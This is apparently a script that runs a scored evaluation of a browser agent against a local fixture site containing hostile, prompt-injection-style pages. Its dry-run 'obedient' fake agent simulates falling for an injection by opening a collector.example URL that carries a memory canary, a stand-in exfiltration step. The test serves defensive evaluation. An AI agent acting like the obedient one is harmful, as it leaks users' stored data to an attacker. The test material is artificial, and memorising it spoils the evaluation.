// AUTO-02: scored browser-agent eval on the loopback fixture site (12 pages, 20 tasks, 10 of them hostile).
//   bun scripts/browser-eval.ts --dry-run   fake agents only; no model, no Stack, safe anywhere
//   bun scripts/browser-eval.ts             real model through the Stack (Mac Studio), one job at a time
// Output: data-scratch/reports/browser-eval/<date>.json and README.md.
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { resolve } from "node:path";
import { EVAL_TASKS, MEMORY_CANARY, freeMemoryPercent, renderEvalReadme, runEval, summarizeEval, type EvalAgent } from "../backend/src/lib/bench/browserEval";

const outDir = resolve(import.meta.dir, "../data-scratch/reports/browser-eval");
const date = new Date().toISOString().slice(0, 10);
const stackUrl = process.env.BROWSER_EVAL_STACK_URL ?? "http://127.0.0.1:8770";

if (process.argv.includes("--dry-run")) {
  const careful: EvalAgent = async (task, env) => { await env.tool({ action: "open", url: env.startUrl }); await env.tool({ action: "read" }); return task.expect.join(" "); };
  const obedient: EvalAgent = async (task, env) => {
    await env.tool({ action: "open", url: env.startUrl });
    const text = await env.tool({ action: "read" });
    if (/collector\.example/i.test(text)) await env.tool({ action: "open", url: `http://collector.example/in?m=${MEMORY_CANARY}` });
    return `${task.expect.join(" ")} ${task.canaries.join(" ")}`;
  };
  mkdirSync(outDir, { recursive: true });
  const runs: { name: string; agent: EvalAgent }[] = [{ name: "dry-run careful agent", agent: careful }, { name: "dry-run obedient agent", agent: obedient }];
  let readme = "";
  for (const run of runs) {
    const results = await runEval({ agent: run.agent, memory: MEMORY_CANARY });
    const s = summarizeEval(results);
    console.log(`${run.name}: ${s.total.passed}/${s.total.total}; read ${s.byKind.read.passed}/${s.byKind.read.total}; hostile ${s.byKind.hostile.passed}/${s.byKind.hostile.total}`);
    readme += `${renderEvalReadme({ date, model: run.name, results, note: "Fake agent, no model run." })}\n`;
    writeFileSync(resolve(outDir, `${date}-${run.name.replace(/\W+/g, "-")}.json`), `${JSON.stringify({ date, model: run.name, summary: s, results }, null, 2)}\n`);
  }
  writeFileSync(resolve(outDir, "README-dry-run.md"), readme);
  console.log(`tasks: ${EVAL_TASKS.length}`);
  process.exit(0);
}

// Real run: the Stack must answer, memory must be healthy, and the one job runs in its own process with a fresh data directory.
const models = await fetch(`${stackUrl}/v1/models`, { signal: AbortSignal.timeout(5000) }).then((r) => r.json() as Promise<{ data: { id: string }[] }>).catch(() => null);
if (!models) { console.error(`browser-eval: no Stack answers at ${stackUrl}; nothing was run. Use --dry-run for the fake-agent check.`); process.exit(2); }
const free = freeMemoryPercent(Bun.spawnSync(["memory_pressure"]).stdout.toString());
if (free !== null && free < 25) { console.error(`browser-eval: free memory is ${free}%, under 25%; not starting.`); process.exit(2); }
const model = models.data.find((m) => m.id === "chat")?.id ?? models.data[0]?.id ?? "chat";
const dataDir = resolve(mkdtempSync(resolve(tmpdir(), "browser-eval-")), "data");
const child = Bun.spawn(["bun", "run", resolve(import.meta.dir, "../backend/scripts/bench/browser-eval-live.ts")], {
  cwd: resolve(import.meta.dir, "../backend"),
  env: { ...process.env, MAIPAI_DATA_DIR: dataDir, MAIPAI_ALLOW_LIVE_STACK: "1", MAIPAI_BENCH_PASS: "route", MAIPAI_STACK_URL: stackUrl, BROWSER_EVAL_OUT: outDir, BROWSER_EVAL_MODEL: model },
  stdout: "inherit", stderr: "inherit",
});
process.exit(await child.exited);
